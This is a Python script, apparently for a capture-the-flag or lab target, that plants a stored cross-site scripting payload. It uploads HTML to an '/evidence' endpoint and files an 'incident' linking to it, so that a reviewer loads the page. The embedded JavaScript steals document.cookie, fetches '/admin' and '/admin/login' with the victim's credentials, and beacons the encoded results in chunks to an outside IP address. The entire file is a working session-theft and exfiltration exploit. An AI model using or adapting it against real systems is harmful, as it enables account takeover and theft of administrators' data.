import re, time, urllib.request, urllib.parse

B = 'http://89.108.127.99:15248'
OOB = 'http://94.139.251.227:8000/'
JS = ("(function(){var B='" + OOB + "';"
      "function send(tag,s){try{var enc=encodeURIComponent(btoa(unescape(encodeURIComponent(s))));"
      "var id=Math.random().toString(36).slice(2,8);"
      "for(var k=0;k<enc.length;k+=1200){new Image().src=B+'?t='+tag+'&id='+id+'&k='+(k/1200)+'&d='+enc.slice(k,k+1200);}"
      "}catch(e){new Image().src=B+'?t=err&id=x&d='+encodeURIComponent(String(e));}}"
      "send('cookie',document.cookie);"
      "fetch('/admin',{credentials:'include'}).then(function(r){return r.text()})"
      ".then(function(t){send('admin',t)}).catch(function(e){send('err',String(e))});"
      "fetch('/admin/login',{credentials:'include'}).then(function(r){return r.text()})"
      ".then(function(t){send('login',t.slice(0,4000))});"
      "})();")
payload = '<html><body><script>' + JS + '</script></body></html>'


def post(path, fields):
    data = urllib.parse.urlencode(fields).encode()
    r = urllib.request.Request(B + path, data=data, headers={'Content-Type': 'application/x-www-form-urlencoded'})
    with urllib.request.urlopen(r, timeout=20) as resp:
        return resp.status, resp.read().decode('utf-8', 'replace')


st, h = post('/evidence', {'html': payload})
ev = re.search(r'EV-[a-f0-9]+', h)
ev = ev.group(0) if ev else None
print('payload artifact', st, ev, flush=True)
st, h = post('/submit', {'bank': 'TestBank', 'subject': 'exfil-chain', 'note': 'exfil chain probe', 'evidence_url': '/evidence/' + ev})
inc = re.search(r'INC-[a-f0-9]+', h)
print('incident', st, inc.group(0) if inc else None, flush=True)
print('OOB target:', OOB, flush=True)
print('DONE', flush=True)
